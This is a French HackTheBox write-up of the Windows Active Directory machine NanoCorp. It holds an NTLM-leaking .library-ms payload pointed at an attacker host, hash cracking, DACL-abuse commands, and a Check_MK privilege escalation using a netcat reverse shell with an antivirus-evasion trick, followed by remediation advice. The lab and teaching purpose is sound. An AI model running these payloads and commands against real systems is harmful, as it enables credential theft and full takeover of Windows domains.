---
id: "HTB-2026-NANOCORP"
title: "HTB NanoCorp : writeup fuite NTLM vers SYSTEM (Difficile Windows)"
seoTitle: "HTB NanoCorp : writeup fuite NTLM vers SYSTEM"
seoDescription: "Writeup HTB NanoCorp (nanocorp.htb), Windows AD difficile : coercition NTLM (CVE-2025-24071), DACL vers WinRM, puis Check_MK CVE-2024-0670 en SYSTEM."
excerpt: "Writeup HTB NanoCorp (nanocorp.htb), Windows AD difficile : coercition NTLM (CVE-2025-24071), DACL vers WinRM, puis Check_MK CVE-2024-0670 en SYSTEM."
date: "2026-12-08"
updated: "2026-12-08"
retired: "2026-06-20"
tags: ["WRITEUP", "HACKTHEBOX", "WINDOWS", "HARD", "ACTIVE-DIRECTORY", "CVE-2025-24071", "CVE-2024-0670", "DACL", "NTLM-COERCION"]
category: "WRITEUP"
platform: "HACKTHEBOX"
target_os: "WINDOWS"
difficulty: "HARD"
icon: "Terminal"
author: "0x7CC"
published: true
---

## Le chemin suivi

NanoCorp est une machine Windows AD difficile dont la chaîne, consignée dans les notes, est : **forcer une authentification NTLM depuis une application web de recrutement (CVE-2025-24071) pour capturer `web_svc` → la casser → parcourir un chemin DACL (`web_svc` → IT_SUPPORT → `monitoring_svc`) → WinRM en `monitoring_svc` (flag utilisateur) → abuser de la boucle de commandes de l'agent Check_MK exécutée en SYSTEM (CVE-2024-0670) pour un shell SYSTEM**. C'est une étude nette de deux thèmes : forcer un hôte à s'authentifier vers vous, et transformer une chaîne de droits Active Directory en accès.

`nanocorp.htb` est le domaine, `dc01.nanocorp.htb` le DC, et `hire.nanocorp.htb` un vhost web sur le même hôte. `<LAB_IP>` est l'adresse par session et `<ATTACKER_IP>` votre IP VPN ; mots de passe, hashes et flags sont masqués. L'horloge du DC avance d'environ 7 heures, donc les étapes Kerberos tournent sous `faketime`.

## Forcer une authentification NTLM depuis l'application web

Le site `hire.nanocorp.htb` permet aux candidats de téléverser un CV sous forme de `.zip`.

### Pourquoi un `.library-ms` dans un zip fait fuiter un hash

CVE-2025-24071 est une fuite NTLM via les fichiers Windows Library. Un fichier `.library-ms` est un XML pouvant déclarer une URL `simpleLocation`. Lorsque l'Explorateur Windows (ou un processus d'indexation/aperçu) traite un tel fichier — y compris extrait d'une archive téléversée sur le serveur — il résout cet emplacement. En le pointant vers un chemin UNC (`\\<ATTACKER_IP>\share`), l'hôte se connecte en SMB et s'authentifie automatiquement, envoyant le NetNTLMv2 du compte de service. Aucun code ne s'exécute ; le simple traitement du fichier fait fuiter un hash.

```xml
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
  <searchConnectorDescriptionList><searchConnectorDescription>
    <simpleLocation><url>\\<ATTACKER_IP>\share</url></simpleLocation>
  </searchConnectorDescription></searchConnectorDescriptionList>
</libraryDescription>
```

On zippe la charge, on lance Responder pour capter l'authentification SMB, et on la soumet via le formulaire d'upload :

```bash
(cd loot && zip exploit.zip payload.library-ms)
# Responder -I tun0 dans un autre terminal
curl -s -X POST http://hire.nanocorp.htb/upload.php \
  -F "fullname=Test" -F "email=t@t.com" -F "position=Software Engineer" \
  -F "resume=@loot/exploit.zip;type=application/zip"
```

Responder journalise un NetNTLMv2 pour `web_svc`. Un NetNTLMv2 est un défi-réponse salé : il ne peut pas être rejoué directement, mais il est cassable hors ligne :

```bash
hashcat -m 5600 loot/hash.txt /usr/share/wordlists/rockyou.txt
```

On récupère le mot de passe de `web_svc`.

## Parcourir le chemin DACL vers `monitoring_svc`

BloodHound révèle une chaîne d'escalade propre de droits sur objets :

```text
web_svc --[AddSelf]--> IT_SUPPORT --[ForceChangePassword]--> monitoring_svc --[MemberOf]--> Remote Management Users
```

### Pourquoi chaque arête est exploitable

`AddSelf` sur un groupe signifie que vous pouvez vous y ajouter *vous-même* — `web_svc` peut donc rejoindre `IT_SUPPORT`. `IT_SUPPORT` détient `ForceChangePassword` sur `monitoring_svc`, ce qui permet de définir le mot de passe de ce compte sans connaître l'ancien. Et `monitoring_svc` est dans Remote Management Users, ce qui donne WinRM. Une subtilité importante : `monitoring_svc` est dans **Protected Users**, donc NTLM lui est refusé et il faut s'authentifier en Kerberos.

```bash
bloodyAD --host <LAB_IP> -d nanocorp.htb -u web_svc -p '<PASSWORD>' add groupMember IT_SUPPORT web_svc
bloodyAD --host <LAB_IP> -d nanocorp.htb -u web_svc -p '<PASSWORD>' set password monitoring_svc '<NEW_PASSWORD>'
getTGT.py 'nanocorp.htb/monitoring_svc:<NEW_PASSWORD>' -dc-ip <LAB_IP>
evil-winrm -i dc01.nanocorp.htb -u monitoring_svc -p '<NEW_PASSWORD>' -r NANOCORP.HTB -S
```

Comme l'horloge du DC est décalée et que Protected Users force Kerberos, on exécute ces commandes dans un shell `faketime` aligné sur l'heure du DC ; le `getTGT.py` pur-Python d'impacket tolère le décalage là où des outils fondés sur GSSAPI peuvent échouer. La session WinRM lit `user.txt`.

## Root : abuser de l'agent Check_MK (CVE-2024-0670)

### Pourquoi un agent de supervision est une escalade de privilèges

L'hôte exécute l'agent de supervision Check_MK, dont le contrôleur tourne en `NT AUTHORITY\SYSTEM`. Un mécanisme hérité dans les versions affectées lui fait scanner périodiquement `C:\Windows\Temp` et exécuter les fichiers correspondant à `cmk_all_*.cmd` — or `C:\Windows\Temp` est inscriptible par les utilisateurs authentifiés. Tout `.cmd` que vous y déposez s'exécute donc en SYSTEM au prochain cycle de l'agent. C'est CVE-2024-0670.

Trois obstacles pratiques apparaissent, chacun avec un contournement simple :

- **Les anciens fichiers de trap sont verrouillés.** Des `cmk_all_*.cmd` antérieurs peuvent exister, détenus/verrouillés par SYSTEM, impossibles à écraser. On utilise une plage de noms fraîche et garantie vide (ex. `cmk_all_8000_0.cmd` à `cmk_all_10000_0.cmd`).
- **L'antivirus détecte la charge évidente.** Un simple `nc.exe -e cmd.exe` est signé. Découper le drapeau `-e` dans des variables d'environnement du script batch (`set "a=-" & set "b=e" & nc.exe %a%%b% ...`) contourne la signature simple.
- **Limites de taille de message WinRM.** Écrire des milliers de fichiers de trap en une requête dépasse la limite du protocole ; on les crée par lots (environ 100 par batch).

On déploie les traps, on téléverse `nc.exe`, et on déclenche l'agent — réparer son MSI (`msiexec /fa {GUID} /qn`) force un cycle immédiat plutôt que d'attendre :

```powershell
# depuis la session WinRM monitoring_svc, après avoir déposé nc.exe et les traps cmk_all_*.cmd
Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList 'msiexec.exe /fa {GUID} /qn'
```

L'agent exécute un `.cmd` déposé en SYSTEM et le reverse shell arrive avec tous les privilèges, livrant `root.txt`.

## Remédiation et vérifications

- Corriger la fuite NTLM des fichiers Library (CVE-2025-24071) et, plus largement, traiter toute fonctionnalité qui traite des fichiers fournis par l'attaquant sur un serveur comme un risque de coercition : bloquer le SMB/WebDAV sortant des serveurs et désactiver l'aperçu/indexation automatique des uploads.
- Auditer et briser les chaînes DACL : `AddSelf` vers un groupe sensible plus `ForceChangePassword` vers un compte capable de WinRM constitue un chemin complet de déplacement latéral. Supprimer les arêtes d'écriture inutiles et surveiller les événements d'appartenance de groupe et de réinitialisation de mot de passe.
- Protected Users aide contre le rejeu NTLM mais n'a pas stoppé cette chaîne, car la réinitialisation a donné un mot de passe ; imposer des mots de passe de comptes de service forts et renouvelés pour que le NetNTLMv2 capturé ne soit pas cassable.
- Mettre Check_MK à une version corrigée (CVE-2024-0670) et s'assurer que les agents de supervision n'exécutent pas de fichiers depuis des répertoires inscriptibles par tous. Restreindre l'accès en écriture à `C:\Windows\Temp`.

## Références

- Notes de lab : `rstride/htb` `box/windows/hard/nanocorp/writeup.md`
- [0xdf — HTB: NanoCorp](https://0xdf.gitlab.io/2026/06/20/htb-nanocorp.html) (date de retrait : 20 juin 2026)
- [NVD — CVE-2025-24071 (fuite NTLM Windows Library)](https://nvd.nist.gov/vuln/detail/CVE-2025-24071)
- [NVD — CVE-2024-0670 (escalade de privilèges agent Checkmk)](https://nvd.nist.gov/vuln/detail/CVE-2024-0670)
